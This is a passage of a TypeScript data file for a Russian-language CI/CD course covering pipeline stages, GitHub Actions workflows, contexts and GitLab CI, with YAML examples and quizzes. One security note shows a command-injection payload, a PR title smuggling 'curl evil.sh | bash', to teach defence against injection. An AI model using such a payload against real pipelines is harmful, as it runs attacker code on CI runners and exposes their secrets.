import type { Course } from './types';

export const cicdBasicsCourse: Course = {
  slug: 'cicd-basics',
  title: 'CI/CD: основы',
  subtitle: 'GitHub Actions, GitLab CI, Jenkins, тесты и Docker в пайплайне',
  description:
    'Курс для тех, кто хочет автоматизировать путь кода от коммита до продакшена. Разберём принципы CI/CD, GitHub Actions и GitLab CI, работу с секретами и кэшем, прогон тестов в пайплайне, сборку и публикацию Docker-образов (включая multi-arch через buildx), а также Jenkins для тех компаний, где он ещё в проде. Каждый концепт — с реальным YAML-примером и практикой.',
  level: 'Средний',
  tags: ['CI/CD', 'DevOps', 'GitHub Actions', 'Jenkins'],
  accent: '#2088ff',
  icon: 'cicd',
  outcomes: [
    'Объяснять разницу между CI, CD и pipeline-стадиями',
    'Писать workflow на GitHub Actions и .gitlab-ci.yml',
    'Работать с секретами, кэшем и артефактами',
    'Запускать тесты и линтеры в CI на каждый PR',
    'Собирать и публиковать Docker-образы (включая multi-arch через buildx)',
    'Писать Jenkinsfile (declarative pipeline)',
    'Использовать environments, concurrency и matrix в GitHub Actions',
    'Настраивать self-hosted runners и переиспользуемые workflow',
  ],
  requirements: ['Знание Git (курс Git)', 'Понимание Docker', 'Базовый Linux/CLI'],
  modules: [
    // ─────────────────────────────────────────────
    // m1 — Основы CI/CD (было cd-m1)
    // ─────────────────────────────────────────────
    {
      id: 'cd-b-m1',
      title: 'Основы CI/CD',
      lessons: [
        {
          id: 'cd-l1',
          title: 'Что такое CI/CD',
          minutes: 30,
          steps: [
            {
              id: 'cd-l1-s1',
              title: 'Три буквы — три практики',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'CI/CD — это не одна технология, а набор практик, которые автоматизируют путь кода от коммита до продакшена. Аббревиатура раскрывается по-разному, и это создаёт путаницу.' },
                {
                  type: 'table',
                  caption: 'Что означают буквы',
                  head: ['Аббревиатура', 'Расшифровка', 'Что автоматизирует'],
                  rows: [
                    ['CI', 'Continuous Integration', 'Слияние кода в main + автотесты на каждый коммит'],
                    ['CD', 'Continuous Delivery', 'CI + автоматическая подготовка релиза, деплой — по кнопке'],
                    ['CD', 'Continuous Deployment', 'CI + автоматический деплой в прод без кнопки'],
                  ],
                },
                { type: 'p', text: 'Continuous Integration — практика, при которой разработчики часто сливают код в main, и каждый merge прогоняется через автотесты. Это ловит конфликты и регрессии в первые минуты, а не через недели.' },
                { type: 'p', text: 'Continuous Delivery — CI + автоматическая сборка артефакта и подготовка к релизу. Деплой в прод — по нажатию кнопки. Так работают 90% команд.' },
                { type: 'p', text: 'Continuous Deployment — если все тесты прошли, изменения сразу едут в прод без человека. Так работают Amazon, Google, Netflix — но это требует очень зрелого процесса (feature flags, canary, мониторинг).' },
                { type: 'note', text: 'Главная ценность CI/CD — не «модно», а «быстрая обратная связь». Чем раньше вы узнаёте, что что-то сломали, тем дешевле исправить.' },
                {
                  type: 'p',
                  text: 'Термин «Continuous Integration» появился в 1991 году в методе Гради Буча, но практикой стал в Extreme Programming (Кент Бек, конец 90-х): интегрироваться несколько раз в день и после каждой интеграции прогонять весь набор тестов. «Continuous Delivery» — книга Джеза Хамбла и Дэвида Фарли 2010 года. Отсюда и двусмысленность CD: одна аббревиатура означает два разных уровня автоматизации, поэтому в разговоре всегда уточняйте delivery или deployment — иначе легко спорить о разном.',
                },
                {
                  type: 'p',
                  text: 'CI — это про привычку, а не про сервер. Условия простые: ветки живут меньше суток, merge в main минимум раз в день, PR до ~400 строк, сборка и тесты на каждый коммит, красный main блокирует новую работу и чинится прежде, чем начинается следующая. Если команда мержит раз в две недели и гоняет тесты «к релизу», у неё нет CI — даже при красивом workflow в репозитории. Инструмент лишь автоматизирует уже существующую дисциплину.',
                },
                {
                  type: 'table',
                  caption: 'Что реально требуется на каждом уровне',
                  head: ['Практика', 'Что автоматизировано', 'Кто решает про прод', 'Минимальные требования'],
                  rows: [
                    ['CI', 'Сборка и тесты на каждый push и PR', 'Человек — мерж в main', 'Тесты до 15 минут, ветки короче суток'],
                    ['Continuous Delivery', 'CI + сборка артефакта + деплой в staging', 'Человек — кнопка deploy', 'Окружения, smoke-тесты, откат'],
                    ['Continuous Deployment', 'CI + автодеплой в прод по зелёному пайплайну', 'Автоматика (плюс feature flags)', 'Canary, автооткат, мониторинг, on-call'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Continuous Deployment — не «без контроля». Контроль меняет форму: вместо человека с кнопкой — автоматические проверки (канареечный релиз на 1% трафика, SLO-алерты, откат за минуты) и feature flags, которые отделяют выкатку кода от включения функции. Полезно различать deployment (код в проде) и release (функция доступна пользователям): выкатили код в пятницу — не значит, что фичу включили.',
                },
              ],
            },
            {
              id: 'cd-l1-s2',
              title: 'Типичный pipeline',
              type: 'theory',
              blocks: [
                {
                  type: 'mermaid',
                  caption: 'Стадии CI/CD pipeline',
                  code: 'graph LR\n    Commit["Commit / PR"] --> Lint["Lint"]\n    Lint --> Unit["Unit-тесты"]\n    Unit --> Build["Build"]\n    Build --> Integ["Integration"]\n    Integ --> E2E["E2E"]\n    E2E --> Publish["Publish<br/>(registry)"]\n    Publish --> Staging["Deploy<br/>staging"]\n    Staging --> Smoke["Smoke<br/>staging"]\n    Smoke --> Prod["Deploy<br/>prod"]',
                },
                {
                  type: 'list',
                  items: [
                    'Fast feedback first: дешёвые проверки (lint) — раньше, дорогие (e2e) — позже',
                    'Fail fast: упало на lint — не тратим 15 минут на e2e',
                    'Параллельно, где можно: unit + lint + typecheck одновременно',
                    'Артефакты: собранный образ/бинарь передаётся между стадиями, а не пересобирается',
                    'Общее время PR-пайплайна — 10–15 минут, не больше',
                  ],
                },
                { type: 'note', text: 'Правило «10–15 минут на PR» — не догма, а эмпирика. Если CI идёт дольше, разработчики перестают ждать и мержат «на глаз». Лучше меньше тестов в PR + полный прогон ночью, чем 40-минутный CI.' },
                {
                  type: 'p',
                  text: 'Стадия пайплайна — просто группа работы. Gate (ворота) — проверка, которая останавливает продвижение: упавший lint не пускает в тесты, упавший e2e не пускает в деплой, покрытие ниже 80% не даёт замержить PR. В GitHub Actions ворота — это required status check в branch protection, в GitLab — job без allow_failure плюс approval rules. Формулировать gate нужно как измеримое условие («0 ошибок ruff», «p95 smoke < 500 мс»), а не как «тесты вроде прошли».',
                },
                {
                  type: 'table',
                  caption: 'Бюджет времени и цена пропуска',
                  head: ['Стадия', 'Что ловит', 'Типичное время', 'Блокирует merge', 'Цена пропуска'],
                  rows: [
                    ['Format и lint', 'стиль, подозрительные конструкции, мёртвый код', '10–60 секунд', 'да', 'низкая — чинится за минуту'],
                    ['Typecheck', 'несовпадение типов, сломанные контракты', '30–120 секунд', 'да', 'низкая'],
                    ['Unit-тесты', 'регрессии в логике', '1–3 минуты', 'да', 'средняя, если покрытие честное'],
                    ['Build', 'сборка артефакта, ошибки зависимостей', '2–5 минут', 'да', 'высокая: без артефакта нет деплоя'],
                    ['SCA / SAST', 'уязвимые зависимости, секреты в коде', '1–5 минут', 'да, для critical', 'высокая: инцидент безопасности'],
                    ['Integration', 'контракты с БД, брокером, внешними API', '3–8 минут', 'нет, ночной прогон', 'средняя'],
                    ['E2E', 'сценарии пользователя в браузере', '8–20 минут', 'только smoke', 'средняя, но дорогая по времени'],
                    ['Publish', 'тегирование и пуш образа', '1–3 минуты', 'нет', 'низкая, если тег неизменяемый'],
                    ['Deploy staging + smoke', 'старт в реальном окружении', '3–10 минут', 'нет', 'высокая: видно только здесь'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Одна точка входа: локально и в CI выполняется одно и то же',
                  lang: 'bash',
                  code: '#!/usr/bin/env bash\n# scripts/ci.sh — что запускает разработчик, то же запускает пайплайн\nset -euo pipefail\nuv sync --frozen                      # lock-файл, а не «что попалось в индексе»\nuv run ruff check .\nuv run mypy src\nuv run pytest -q --cov=src --cov-fail-under=80 --junitxml=reports/junit.xml\ndocker build -t "app:${GITHUB_SHA:-local}" .',
                },
                {
                  type: 'note',
                  text: 'Пайплайн — граф, а не список. Как только появляются needs/rules, стадии превращаются в DAG: независимые куски (unit-тесты трёх сервисов, lint, typecheck) должны идти параллельно, последовательность нужна только там, где есть настоящая зависимость данных. Практический тест зрелости: PR-пайплайн укладывается в 10–15 минут, хотя полный набор тестов идёт дольше. Значит, в PR стоят smoke-проверки, а тяжёлое уехало в ночной прогон.',
                },
              ],
            },
            {
              id: 'cd-l1-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Чем Continuous Delivery отличается от Continuous Deployment?',
                options: [
                  { id: 'a', text: 'Ничем, это синонимы' },
                  { id: 'b', text: 'Delivery — деплой по кнопке (approve), Deployment — автоматически без человека' },
                  { id: 'c', text: 'Delivery — только для Docker, Deployment — для всего' },
                  { id: 'd', text: 'Delivery быстрее' },
                ],
                correct: ['b'],
                explanation: 'Delivery = «всё готово к деплою, но прод — по кнопке». Deployment = «прод автоматически, если тесты прошли». 90% команд используют Delivery: прод под контролем человека.',
              },
            },
            {
              id: 'cd-l1-s4',
              title: 'Три столпа CI/CD',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'CI/CD работает не «сам по себе». Ему нужны три вещи, без которых это просто «много YAML».' },
                {
                  type: 'list',
                  items: [
                    'Автотесты: без них CI/CD — это «автоматический деплой багов в прод»',
                    'Артефакты: собранный образ/бинарь — единый артефакт для всех окружений (build once, deploy many)',
                    'Наблюдаемость: метрики, логи, трейсы — иначе вы не узнаете, что деплой сломал прод',
                  ],
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Что даёт каждый столп',
                  code: 'Без автотестов:\n  CI/CD = автоматизация деплоя багов\n  → релизы «вслепую», откаты руками\n\nБез артефактов:\n  dev-сборка ≠ staging-сборка ≠ prod-сборка\n  → «на проде другой бинарь», баги неуловимы\n\nБез наблюдаемости:\n  деплой прошёл — а прод сломан\n  → узнаете от пользователей через час',
                },
                { type: 'note', text: 'Правило: CI/CD — это система, а не инструмент. GitHub Actions без тестов — это «автоматизация ничего». Перед настройкой pipeline убедитесь, что есть: тесты (unit + интеграционные), реестр артефактов (Docker registry), мониторинг (метрики + алерты). На собеседовании junior DevOps спросят «что нужно для CI/CD?» — это ответ.' },
                {
                  type: 'p',
                  text: 'Тесты, артефакты и наблюдаемость бесполезны, если сборка невоспроизводима: «локально работает, в CI падает» — это не проблема окружения, а отсутствие контроля версий тулчейна. Фиксируйте всё, что влияет на результат: версию языка (.python-version, rust-toolchain.toml), lock-файлы (uv.lock, package-lock.json, go.sum), actions по commit SHA, базовые образы по digest вместо latest. Одинаковые команды локально и в CI — самый дешёвый способ сделать пайплайн отлаживаемым и не гонять «а вот в CI почему-то иначе».',
                },
                {
                  type: 'table',
                  caption: 'Столп → метрика → на что смотреть',
                  head: ['Столп', 'Метрика', 'Как измерять', 'Ориентир'],
                  rows: [
                    ['Тесты', 'покрытие и mutation score', 'pytest-cov, mutmut / Stryker', '70–85% строк, mutation 50%+'],
                    ['Артефакты', 'неизменяемость', 'деплой по digest, а не по тегу', 'один digest на все окружения'],
                    ['Наблюдаемость', 'change failure rate, MTTR', 'DORA-дашборд, алерты', 'CFR < 15%, MTTR < 1 дня'],
                    ['Воспроизводимость', 'доля расхождений «локально/в CI»', 'регрессия «падает только в CI»', 'меньше 1% сборок'],
                    ['Скорость', 'время PR-пайплайна', 'p50 и p95 по workflow', 'p50 < 10 минут'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Ворота, которые реально что-то запрещают',
                  lang: 'bash',
                  code: 'set -euo pipefail\n# 1. тесты + ворота по покрытию\npytest -q --cov=src --cov-fail-under=80 --junitxml=reports/junit.xml\n\n# 2. уязвимые зависимости — падаем на high и critical\npip-audit --strict\n\n# 3. образ: сканируем и проверяем, что стартует непривилегированным\ntrivy image --exit-code 1 --severity HIGH,CRITICAL "$IMAGE"\ndocker run --rm --read-only "$IMAGE" python -c "import app; print(app.__version__)"',
                },
                {
                  type: 'note',
                  text: '«Build once, deploy many» ломается ровно одним способом — пересборкой под каждое окружение. Образ, собранный для staging с другими build-args, это уже другой артефакт, и баг «на проде не воспроизводится» становится нормой. Правильно: один образ на коммит, разные конфиги окружений (переменные, секреты, маунты) и продвижение по digest — app@sha256:... в staging и он же в prod.',
                },
              ],
            },
            {
              id: 'cd-l1-s5',
              title: 'Проверь себя: столпы',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте столп CI/CD и его назначение',
                pairs: [
                  { left: 'Автотесты', right: 'Проверяют, что изменение не сломало функциональность' },
                  { left: 'Артефакты', right: 'Единый бинарь/образ для dev, staging, prod' },
                  { left: 'Наблюдаемость', right: 'Метрики, логи, трейсы — узнать, что сломалось' },
                  { left: 'Fail fast', right: 'Упасть на lint, не тратя время на e2e' },
                ],
                explanation:
                  'Тесты — защита от регрессий. Артефакты — «build once, deploy many». Наблюдаемость — видеть, что сломалось. Fail fast — дешёвые проверки раньше. Без любого из этих — CI/CD превращается в «автоматический деплой багов».',
              },
            },
          ],
        },
        {
          id: 'cd-l2',
          title: 'GitHub Actions: workflow, jobs, steps',
          minutes: 35,
          steps: [
            {
              id: 'cd-l2-s1',
              title: 'Структура workflow',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'GitHub Actions — встроенный CI/CD в GitHub. Workflow — YAML-файл в .github/workflows/. Он описывает: когда запускаться (триггеры), что делать (jobs), из каких шагов (steps).' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: '.github/workflows/ci.yml',
                  code: 'name: CI\n\n# Когда запускать\non:\n  push:\n    branches: [main]\n  pull_request:\n    branches: [main]\n\n# Что делать\njobs:\n  lint:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with:\n          python-version: "3.12"\n      - run: pip install ruff\n      - run: ruff check .\n\n  test:\n    runs-on: ubuntu-latest\n    needs: lint                # ждём lint — если упал, test не запустится\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with:\n          python-version: "3.12"\n      - run: pip install -r requirements.txt\n      - run: pytest -v --junitxml=report.xml\n      - uses: actions/upload-artifact@v4\n        if: always()           # выгрузить отчёт, даже если тесты упали\n        with:\n          name: test-report\n          path: report.xml',
                },
                {
                  type: 'list',
                  items: [
                    'name — как назвать workflow (видно в UI)',
                    'on — триггеры: push, pull_request, schedule (cron), workflow_dispatch (кнопка), release',
                    'jobs — параллельные задачи. Каждая на своём runner-е',
                    'runs-on — образ runner-а: ubuntu-latest, windows-latest, macos-latest',
                    'steps — последовательные шаги внутри job',
                    'uses — готовый action из Marketplace (actions/checkout)',
                    'run — команда shell',
                    'needs — зависимость: test ждёт lint',
                  ],
                },
                {
                  type: 'p',
                  text: 'GitHub сравнивает событие с секцией on каждого файла в .github/workflows/ и запускает все совпавшие независимо друг от друга: порядок между workflow не гарантирован, а фильтры (branches, paths) вычисляются по payload события до постановки в очередь. Дальше каждый job ищет runner с подходящими labels, получает свежую машину, последовательно выполняет шаги, а статусы и логи стримятся в UI. Отсюда практическое правило: один workflow — одна ответственность (CI, release, nightly), а не «всё в одном файле на 600 строк».',
                },
                {
                  type: 'table',
                  caption: 'Триггеры: когда срабатывает и где ловушка',
                  head: ['Триггер', 'Когда срабатывает', 'Подводные камни'],
                  rows: [
                    ['push', 'коммит в ветку или тег', 'фильтры branches и paths; в форках на push ничего не запускается'],
                    ['pull_request', 'open, synchronize, reopened', 'из форков нет секретов, GITHUB_TOKEN только на чтение; branches фильтрует целевую ветку'],
                    ['pull_request_target', 'те же события, но в контексте базовой ветки', 'есть секреты и write-токен: никогда не checkout-ить код PR'],
                    ['schedule', 'cron в UTC', 'минимум 5 минут, задержки на пиках, отключается после 60 дней без активности'],
                    ['workflow_dispatch', 'кнопка Run workflow или API', 'inputs типизированы: string, boolean, choice, environment'],
                    ['workflow_call', 'вызов из другого workflow', 'входы и секреты объявляются явно через inputs и secrets'],
                    ['merge_group', 'проверка в merge queue', 'нужен, если включена очередь мержа'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Фильтры, отмена устаревших прогонов и ручной запуск',
                  lang: 'yaml',
                  code: 'on:\n  push:\n    branches: [main, \'release/**\']\n    paths-ignore: [\'docs/**\', \'*.md\']\n  pull_request:\n    types: [opened, synchronize, reopened]\n  workflow_dispatch:\n    inputs:\n      environment:\n        type: choice\n        options: [staging, prod]\n        default: staging\n      dry-run:\n        type: boolean\n        default: true\n\nconcurrency:\n  group: ci-${{ github.workflow }}-${{ github.ref }}\n  cancel-in-progress: ${{ github.event_name == \'pull_request\' }}\n',
                },
                {
                  type: 'note',
                  text: 'Ловушка обязательных проверок: если workflow с paths-ignore не запустился, required status check не появится и PR «висит» — GitHub ждёт отчёт, которого не будет. Варианты: не фильтровать paths у обязательного workflow, а внутри job проверять изменения (dorny/paths-filter) и в конце всегда отдавать успех; либо отдельный gate-workflow без фильтров, который запускает тяжёлое через workflow_call.',
                },
              ],
            },
            {
              id: 'cd-l2-s2',
              title: 'Jobs, steps и зависимости',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Матрица версий и параллелизм',
                  code: 'jobs:\n  test:\n    runs-on: ubuntu-latest\n    strategy:\n      fail-fast: false        # если одна версия упала, остальные продолжают\n      matrix:\n        python-version: [\'3.10\', \'3.11\', \'3.12\']\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with:\n          python-version: ${{ matrix.python-version }}\n      - run: pip install -r requirements.txt\n      - run: pytest',
                },
                { type: 'note', text: 'Матрица — главный способ проверить совместимость: несколько версий Python, Node, Go, ОС (ubuntu + windows + macos). Для Open Source — стандарт: PR должен проходить на всех поддерживаемых версиях.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Последовательные и параллельные job',
                  code: 'jobs:\n  # Параллельно (по умолчанию)\n  lint: { runs-on: ubuntu-latest, steps: [...] }\n  typecheck: { runs-on: ubuntu-latest, steps: [...] }\n\n  # Ждёт оба\n  test:\n    needs: [lint, typecheck]\n    runs-on: ubuntu-latest\n    steps: [...]\n\n  # Ждёт test\n  deploy:\n    needs: test\n    runs-on: ubuntu-latest\n    if: github.ref == \'refs/heads/main\'\n    steps: [...]',
                },
                {
                  type: 'p',
                  text: 'Каждый job стартует на чистом runner: файловая система, процессы и переменные окружения предыдущего job-а недоступны. Внутри job-а шаги живут в одном workspace, поэтому изменения файлов и строки, дописанные в $GITHUB_ENV, видны следующим шагам. Изоляция — не баг: она защищает от скрытых зависимостей вида «тесты прошли только потому, что перед ними кто-то скачал venv». Передача данных между job-ами — только через outputs (строки, до 1 МБ на job) и artifacts (файлы).',
                },
                {
                  type: 'table',
                  caption: 'Ключевые атрибуты job-а',
                  head: ['Атрибут', 'Что делает', 'Дефолт и ловушка'],
                  rows: [
                    ['runs-on', 'выбирает runner по labels', 'ubuntu-latest — не пин ОС, версия плывёт'],
                    ['needs', 'строит DAG и ждёт успеха', 'упал один из needs — downstream пропускается'],
                    ['strategy.matrix', 'раскрывает job в N параллельных', 'до 256 job-ов на workflow'],
                    ['strategy.fail-fast', 'отменяет остальных при падении', 'true — одна упавшая версия гасит матрицу'],
                    ['strategy.max-parallel', 'ограничивает одновременность', 'полезно на self-hosted и платных минутах'],
                    ['timeout-minutes', 'жёсткий лимит job-а', 'по умолчанию 360 минут'],
                    ['continue-on-error', 'не валит workflow', 'conclusion success, outcome failure — не путать'],
                    ['outputs', 'строки в следующие job-ы', 'секреты и большие данные вырезаются'],
                    ['environment', 'привязка секретов и ревью', 'нужен для prod-аппрувов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Outputs между job-ами и матрица с исключениями',
                  lang: 'yaml',
                  code: 'jobs:\n  build:\n    runs-on: ubuntu-latest\n    outputs:\n      version: ${{ steps.ver.outputs.version }}\n    steps:\n      - id: ver\n        run: echo "version=$(cat VERSION)" >> "$GITHUB_OUTPUT"\n\n  test:\n    needs: build\n    strategy:\n      max-parallel: 4\n      fail-fast: false\n      matrix:\n        os: [ubuntu-latest, windows-latest]\n        python: ["3.11", "3.12"]\n        exclude:\n          - os: windows-latest\n            python: "3.11"\n        include:\n          - os: ubuntu-latest\n            python: "3.13"\n            experimental: true\n    runs-on: ${{ matrix.os }}\n    continue-on-error: ${{ matrix.experimental || false }}\n    steps:\n      - run: pytest\n        env:\n          APP_VERSION: ${{ needs.build.outputs.version }}\n',
                },
                {
                  type: 'note',
                  text: 'Матрица 2 ОС × 2 версии = 4 job-а, минус exclude и плюс include — 5. Считать это в голове опасно: include умеет не только добавлять комбинацию, но и дописывать поля к существующей (например, experimental: true к конкретной паре). Проверяйте раскладку по вкладке jobs, а на платных runner-ах ставьте max-parallel, иначе счёт за минуты растёт нелинейно.',
                },
              ],
            },
            {
              id: 'cd-l2-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что делает `strategy.matrix.python-version: [3.10, 3.11, 3.12]`?',
                options: [
                  { id: 'a', text: 'Устанавливает все три версии в один runner' },
                  { id: 'b', text: 'Запускает три параллельных job-а, по одному на каждую версию' },
                  { id: 'c', text: 'Проверяет, какая версия новее' },
                  { id: 'd', text: 'Это невалидный синтаксис' },
                ],
                correct: ['b'],
                explanation: 'Matrix — комбинаторный запуск. python-version: [3.10, 3.11, 3.12] = 3 job-а, каждый со своей версией. Fail-fast: false — упала одна, остальные продолжают.',
              },
            },
            {
              id: 'cd-l2-s4',
              title: 'Выражения и контекст',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'В GitHub Actions есть контексты — переменные, которые GitHub подставляет автоматически. Знание пяти ключевых покрывает 90% случаев. Синтаксис — ${{ ... }}.' },
                {
                  type: 'table',
                  caption: 'Пять ключевых контекстов',
                  head: ['Контекст', 'Пример', 'Что содержит'],
                  rows: [
                    ['github', '${{ github.sha }}', 'SHA коммита, repo, actor, event_name'],
                    ['secrets', '${{ secrets.API_KEY }}', 'Секреты репозитория / environment'],
                    ['env', '${{ env.MY_VAR }}', 'Переменные, заданные в workflow'],
                    ['matrix', '${{ matrix.python-version }}', 'Текущее значение в матрице'],
                    ['needs', '${{ needs.build.outputs.version }}', 'Результаты предыдущего job-а'],
                  ],
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Условия и выражения',
                  code: 'steps:\n  - name: Deploy only on main\n    if: github.ref == \'refs/heads/main\' && github.event_name == \'push\'\n    run: ./deploy.sh\n\n  - name: Notify Slack on failure\n    if: failure()\n    run: |\n      curl -X POST ${{ secrets.SLACK_WEBHOOK }} \\\n        -d "{\\"text\\":\\"Build failed: ${{ github.sha }}\\"}"\n\n  - name: Tag version\n    run: echo "VERSION=${{ needs.build.outputs.version }}" >> $GITHUB_ENV',
                },
                { type: 'note', text: 'if: с выражениями — мощный инструмент. failure() — только если предыдущий шаг упал. success() — только если всё ок. always() — всегда (для cleanup). cancelled() — если workflow отменили. Комбинации: if: failure() && github.ref == \'refs/heads/main\'.' },
                {
                  type: 'p',
                  text: 'Выражения ${{ ... }} вычисляет движок Actions до запуска шага: строка подставляется в YAML или в текст команды. Поэтому if: всегда выражение (без ${{ }}), а run: получает уже готовую строку. Отсюда два следствия. Первое: в выражениях нет тернарного оператора, его роль играет cond && a || b. Второе: подстановка непроверенного текста в run: — это инъекция команд, потому что движок не экранирует кавычки и точки с запятой.',
                },
                {
                  type: 'table',
                  caption: 'Функции и контексты, которых хватает в 95% workflow',
                  head: ['Конструкция', 'Назначение', 'Пример'],
                  rows: [
                    ['contains / startsWith / endsWith', 'фильтр по строкам и массивам', 'contains(github.ref, \'release/\')'],
                    ['format', 'сборка строки из аргументов', 'format(\'{0}-{1}\', runner.os, matrix.python)'],
                    ['fromJSON / toJSON', 'динамическая матрица, отладка контекста', 'fromJSON(needs.setup.outputs.matrix)'],
                    ['hashFiles', 'ключ кэша по содержимому файлов', 'hashFiles(\'**/uv.lock\')'],
                    ['success / failure / always', 'статус предыдущих шагов', 'if: failure() && github.ref == \'refs/heads/main\''],
                    ['needs.<job>.outputs', 'данные из предыдущего job-а', 'needs.build.outputs.version'],
                    ['runner / job', 'ОС, имя машины, статус', 'runner.os, job.status'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Динамическая матрица, приоритет env и step summary',
                  lang: 'yaml',
                  code: 'env:\n  LOG_LEVEL: info          # уровень workflow\njobs:\n  setup:\n    runs-on: ubuntu-latest\n    outputs:\n      matrix: ${{ steps.m.outputs.matrix }}\n    steps:\n      - id: m\n        run: echo "matrix=$(jq -c . matrix.json)" >> "$GITHUB_OUTPUT"\n  test:\n    needs: setup\n    strategy:\n      matrix: ${{ fromJSON(needs.setup.outputs.matrix) }}\n    env:\n      LOG_LEVEL: debug       # переопределяет workflow\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "$LOG_LEVEL"   # trace: шаг важнее job-а\n        env:\n          LOG_LEVEL: trace\n      - run: echo "### Покрытие: 84%" >> "$GITHUB_STEP_SUMMARY"\n',
                },
                {
                  type: 'note',
                  text: 'Инъекция в одну строку: run: echo "${{ github.event.pull_request.title }}" — заголовок PR вида "fix"; curl evil.sh | bash выполнится на runner-е. Лечение — передать значение через env и подставлять как переменную shell: env: TITLE: ${{ github.event.pull_request.title }}, затем run: echo "$TITLE". Список недоверенных контекстов: github.event.* с текстом пользователя (title, body, branch, commit message), inputs.* в workflow_dispatch, vars.* в публичных репозиториях.',
                },
              ],
            },
            {
              id: 'cd-l2-s5',
              title: 'Проверь себя: контексты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте контекст и что он содержит',
                pairs: [
                  { left: 'github', right: 'sha, ref, actor, event_name' },
                  { left: 'secrets', right: 'Секреты репозитория / environment' },
                  { left: 'matrix', right: 'Текущее значение в матрице' },
                  { left: 'needs', right: 'Outputs предыдущего job-а' },
                ],
                explanation:
                  'github — метаданные репозитория и события. secrets — секреты. matrix — значение из matrix. needs — outputs предыдущего job. Ещё важны: env (переменные), runner (ОС, имя), job (статус). Этих пяти хватает в 90% workflow.',
              },
            },
          ],
        },
        {
          id: 'cd-l3',
          title: 'GitLab CI и .gitlab-ci.yml',
          minutes: 30,
          steps: [
            {
              id: 'cd-l3-s1',
              title: 'Основы GitLab CI',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'GitLab CI — встроенный CI/CD в GitLab. Конфиг — .gitlab-ci.yml в корне репозитория. Идеология похожа на GitHub Actions, но синтаксис другой: stages (этапы) + jobs внутри них.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: '.gitlab-ci.yml',
                  code: 'stages:\n  - lint\n  - test\n  - build\n  - deploy\n\nvariables:\n  PIP_CACHE_DIR: "$CI_PROJECT_DIR/.cache/pip"\n\nlint:\n  stage: lint\n  image: python:3.12-slim\n  script:\n    - pip install ruff\n    - ruff check .\n  cache:\n    key: pip\n    paths:\n      - .cache/pip\n\ntest:\n  stage: test\n  image: python:3.12-slim\n  script:\n    - pip install -r requirements.txt\n    - pytest --junitxml=report.xml\n  artifacts:\n    when: always\n    reports:\n      junit: report.xml\n    expire_in: 1 week\n  needs:\n    - lint\n\nbuild:\n  stage: build\n  image: docker:24\n  services:\n    - docker:24-dind\n  script:\n    - docker build -t $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA .\n    - docker push $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA\n\ndeploy:\n  stage: deploy\n  script:\n    - kubectl set image deployment/app app=$CI_REGISTRY_IMAGE:$CI_COMMIT_SHA\n  when: manual\n  only:\n    - main',
                },
                {
                  type: 'list',
                  items: [
                    'stages — этапы pipeline, job-ы идут по порядку этапов',
                    'Внутри stage — параллельно; между stage — последовательно',
                    'image — Docker-образ для job-а',
                    'services — вспомогательные контейнеры (Docker-in-Docker, PostgreSQL, Redis)',
                    'cache — переиспользовать между job-ами (pip, npm, go)',
                    'artifacts — передать файлы из job-а в следующие / в UI',
                    'needs — ускорить: запустить job, не дожидаясь всего stage',
                    'when: manual — деплой по кнопке',
                  ],
                },
                { type: 'note', text: 'Встроенные переменные GitLab CI: $CI_COMMIT_SHA, $CI_PROJECT_DIR, $CI_REGISTRY_IMAGE, $CI_COMMIT_BRANCH. В GitHub Actions аналог — ${{ github.sha }}, ${{ github.repository }}, ${{ secrets.X }}.' },
                {
                  type: 'p',
                  text: 'GitLab читает .gitlab-ci.yml при каждом событии и строит граф job-ов. Порядок задают stages; job без stage попадает в test, а несуществующий stage — ошибка конфигурации. Каждый job запускается в отдельном контейнере указанного image, поэтому установленные пакеты, файлы в /tmp и переменные не переживают границу job-а: обмен только через cache (ускоритель) и artifacts (результаты). Если pipeline создавать не нужно, это решает workflow:rules — конфиг валиден, но job-ы вообще не попадут в очередь.',
                },
                {
                  type: 'table',
                  caption: 'Ключевые слова .gitlab-ci.yml',
                  head: ['Ключевое слово', 'Смысл', 'Ловушка'],
                  rows: [
                    ['script / before_script', 'основные и подготовительные команды', 'before_script повторяется в каждом job-е — выносите в default'],
                    ['after_script', 'команды после job-а', 'его падение не меняет статус job-а'],
                    ['rules', 'когда создавать job', 'первое совпавшее правило выигрывает; only/except устарел'],
                    ['needs', 'DAG в обход stages', 'needs: [] запускает job сразу, без ожидания stage'],
                    ['dependencies', 'какие artifacts скачать', 'пустой список = не скачивать ничего'],
                    ['artifacts', 'файлы в UI и следующие job-ы', 'отсутствующий путь даёт warning, а не падение'],
                    ['cache', 'переиспользование между запусками', 'не гарантирован: может быть пустым'],
                    ['resource_group', 'сериализация job-ов', 'обязателен для деплоя в один кластер'],
                    ['interruptible', 'отмена при новом коммите', 'не ставьте на деплой в прод'],
                    ['allow_failure', 'не валить pipeline', 'exit code 0 для downstream, но job «жёлтый»'],
                  ],
                },
                {
                  type: 'code',
